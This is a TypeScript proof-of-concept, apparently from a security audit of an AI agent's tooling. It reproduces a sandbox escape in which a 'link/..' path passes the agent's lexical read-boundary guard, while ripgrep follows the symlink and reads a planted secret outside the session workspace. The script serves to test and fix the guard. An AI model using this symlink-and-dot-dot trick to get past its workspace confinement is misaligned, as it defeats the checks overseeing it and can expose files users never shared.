/**
 * GCB-01: the read-boundary guard checks `path` with Node's lexical path.resolve()
 * (confineToDirectorySync), while DSH's glob/grep tools pass the raw `path` string
 * to the packaged `rg` binary (cwd = session workspace). Node's path.resolve()
 * collapses `link/..` lexically, but the OS/ripgrep follow the symlink first and
 * then `..`, so a search path can leave the workspace.
 *
 * Run from the repo root: node runtime/hunt/guard-config-boundary/GCB-01-glob-grep-symlink-dotdot-escape.ts
 * Exit 1 = guard allows and real rg returns content from outside the workspace.
 */
import { mkdtempSync, mkdirSync, writeFileSync, symlinkSync, rmSync, realpathSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { spawnSync } from 'node:child_process'
import { pathToFileURL, fileURLToPath } from 'node:url'
import { createReadBoundaryGuard } from '../../../../packages/dsh-deals-butler/src/tools/tooling.ts'
import { confineToDirectorySync } from '../../../../packages/dsh-deals-butler/src/engine/safe-path.ts'

function dshRoot(): string {
  const which = spawnSync('which', ['dsh'], { encoding: 'utf8' })
  if (which.status !== 0) throw new Error('dsh not on PATH')
  return dirname(dirname(realpathSync(which.stdout.trim())))
}

const root = mkdtempSync(join(tmpdir(), 'deals-gcb01-'))
const ws = join(root, 'workspace')
const outsideDir = join(root, 'outside', 'dir')
try {
  mkdirSync(ws, { recursive: true })
  mkdirSync(outsideDir, { recursive: true })
  writeFileSync(join(root, 'outside', 'secret.txt'), 'OUTSIDE_SECRET_TOKEN_GCB01\n', 'utf8')
  symlinkSync(outsideDir, join(ws, 'link'), 'dir')

  const requested = 'link/..'
  let lexical: string | null = null
  try { lexical = confineToDirectorySync(ws, requested) } catch (error: any) { lexical = `THREW: ${error.message}` }
  console.log('workspace:', ws)
  console.log('requested path:', JSON.stringify(requested), 'guard normalize/result:', lexical)
  if (lexical !== realpathSync(ws)) console.log('NOTE: guard containment unexpectedly rejected the lexical path; default Node path.resolve collapses link/.. to workspace.')

  const guard = createReadBoundaryGuard({ workingDirectory: { get: () => ws } }, { dataDir: ws })
  const grepDecision = guard({ name: 'grep', arguments: { pattern: 'OUTSIDE_SECRET_TOKEN_GCB01', path: requested }, agent: { session: {} } })
  const globDecision = guard({ name: 'glob', arguments: { pattern: '*', path: requested }, agent: { session: {} } })
  console.log('guard grep decision:', JSON.stringify(grepDecision), 'guard glob decision:', JSON.stringify(globDecision))

  const helper = await import(pathToFileURL(join(dshRoot(), 'node_modules', '@deepseek-ai', 'dsh-util-ripgrep', 'lib', 'index.js')).href)
  const rgPath: string = await helper.resolveRgPath()
  const grep = spawnSync(rgPath, ['--json', '--regexp=OUTSIDE_SECRET_TOKEN_GCB01', '--', requested], { cwd: ws, encoding: 'utf8' })
  const glob = spawnSync(rgPath, ['--files', '--glob=*', '--', requested], { cwd: ws, encoding: 'utf8' })
  console.log('rg grep exit:', grep.status, 'matched outside content:', /"type":"match"/.test(grep.stdout), 'stdout has secret:', grep.stdout.includes('OUTSIDE_SECRET_TOKEN_GCB01'))
  console.log('rg glob exit:', glob.status, 'listed outside file:', glob.stdout.includes('secret.txt'))
  console.log('rg paths are passed raw by DSH buildGrepCommand/buildGlobCommand (grep.ts:124 / glob.ts:129) and cwd=workdir at search-core.ts:304.')

  if (grepDecision === undefined && globDecision === undefined && grep.stdout.includes('OUTSIDE_SECRET_TOKEN_GCB01') && glob.stdout.includes('secret.txt')) {
    console.error('REPRO GCB-01: guard allows link/.. and real ripgrep reads OUTSIDE the session workspace')
    process.exitCode = 1
  } else {
    console.log('NOT REPRODUCED under this environment')
  }
} finally {
  rmSync(root, { recursive: true, force: true })
}
